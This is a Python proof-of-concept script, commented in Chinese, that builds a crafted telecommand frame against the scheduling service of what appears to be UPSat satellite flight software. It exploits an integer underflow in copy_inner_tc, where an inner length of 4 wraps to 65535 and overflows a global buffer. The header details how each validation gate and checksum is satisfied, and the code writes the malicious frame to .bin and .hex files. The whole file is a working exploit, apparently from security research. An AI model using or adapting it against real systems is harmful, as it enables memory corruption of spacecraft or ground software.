#!/usr/bin/env python
# encoding: utf-8
# ------------------------------------------------------------------
# @FileName     : build_poc_n1.py
# @Author       : zqy
# @Version:     : python3.13
# @Time         : 2026/12/23
# @Software     : VSCode
# @Description  : 候选 N1 PoC——copy_inner_tc 内层长度减法下溢（单帧 INSERT）
# @Details      :
#   【机制】parse_sch_packet 把 copy_inner_tc(&data[14], &槽.tc_pck,
#     tc_pkt->len-14) 直呼进池槽（scheduling_service.c 原始 :966，槽
#     tc_pck.data=innerd 行 210B，init :51）。外层 payload=25 → size=11 →
#     长度一致性守卫（原始 :816）要求内层 len==size-7=4（buf[4..5] 大端
#     =0x0004）→ 原始 :820 pkt->len = 4-5 回绕 65535 → 拷贝环（原始
#     :867-869）向 innerd 行写 65535 字节：越过 innerd[15][210] 全员与
#     sch_mem_pool 全局边界（ASan global-buffer-overflow），同时源读越出
#     pkt_pool 行。全部门（:894-951 的 sub_sched=1/num_tc=1/intrlck=0/
#     assmnt=1/sch_evt<LAST/exec_timeout>=MIN、app_id<8、check_existing、
#     CRC、ver/pus/sec_hdr/ack/seq_flags、15/14 表项）攻击者可满足，
#     守卫无关。ser_type/subtype 选 15/14（unpack 表 ST15 行 TC 放行 14）。
#   【门】外层 len=25 使 buf[7]/buf[8]（ser 字节，载荷偏移 21/22）落在
#     载荷内可控——len=21/22 时它们是池残留，表值未知（比清点路更精确）。
#   【用法】python -B build_poc_n1.py   # 生成 n1_copy_inner_tc_underflow.bin/.hex
# ------------------------------------------------------------------
from pathlib import Path

NODE = 1
DEST_ID = 6
SER_SCHS = 11
SUB_INSERT = 4          # SCHS_INSERT_TC_IN_SCH
INNER_SER_TYPE = 15     # 表放行的合法对（unpack ST15 行 TC 含 subtype 14）
INNER_SER_SUB = 14


def xor(buf):
    c = 0
    for b in buf:
        c ^= b
    return c


def build_payload():
    """外层载荷 25 字节：14 字节调度头 + 11 字节内层 TC。"""
    p = bytearray(25)
    p[0] = 1        # sub_schedule_id == 1（:894 门）
    p[1] = 1        # num_of_sch_tc == 1（:899 门）
    p[2] = 0        # intrlck_set_id == 0
    p[3] = 0        # intrlck_ass_id == 0
    p[4] = 1        # assmnt_type == 1
    p[5] = 0        # sch_evt < LAST_EVENTTIME
    p[6:10] = (0).to_bytes(4, "big")      # release_time
    p[10:14] = (100).to_bytes(4, "big")   # exec_timeout >= MIN_SCH_REP_INTRVL
    # 内层 TC（copy_inner_tc 的 buf，11 字节）
    p[14] = 0x18    # ver=0, type=TC, dfield=1
    p[15] = 1       # app_id=1 < LAST_APP_ID=8
    p[16] = 0xC0    # seq_flags=3（高 2 位）
    p[17] = 0x00    # seq_count 低字节
    p[18] = 0x00    # 内层 len 高字节（大端）
    p[19] = 0x04    # 内层 len 低字节：len=4 == size-7=11-7（:816 守卫）
    p[20] = 0x10    # sec_hdr=0, tc_pus=1, ack=0（0x04&0x10=0）
    p[21] = INNER_SER_TYPE   # ser_type=15（表放行）
    p[22] = INNER_SER_SUB    # ser_subtype=14
    p[23] = DEST_ID          # dest_id（copy_inner_tc 不校验）
    p[24] = xor(p[14:24])    # checkSum(buf, size-2=9) 覆盖 buf[0..9]，比较 buf[10]
    return bytes(p)


def build_frame(payload, ser_type, ser_subtype, sequence=0xC000):
    """与 adapter build_ecss_frame 同构（stdio_upsat.py:27-47 实证）。"""
    payload = bytes(payload)
    body = bytearray(10)
    body[0] = 0x18
    body[1] = NODE
    body[2:4] = sequence.to_bytes(2, "big")
    body[4:6] = (len(payload) + 5).to_bytes(2, "big")
    body[6] = 0x10
    body[7] = ser_type
    body[8] = ser_subtype
    body[9] = DEST_ID
    frame = body + payload + b"\x00"
    return bytes(frame) + bytes([xor(frame)])


def main():
    out_dir = Path(__file__).resolve().parent
    payload = build_payload()
    frame = build_frame(payload, SER_SCHS, SUB_INSERT)
    (out_dir / "n1_copy_inner_tc_underflow.bin").write_bytes(frame)
    (out_dir / "n1_copy_inner_tc_underflow.hex").write_text(
        frame.hex() + "\n", encoding="ascii")
    print(f"[n1] payload={len(payload)}B size=payload-14={len(payload)-14} "
          f"内层len=4→回绕65535 帧={len(frame)}B")


if __name__ == "__main__":
    main()
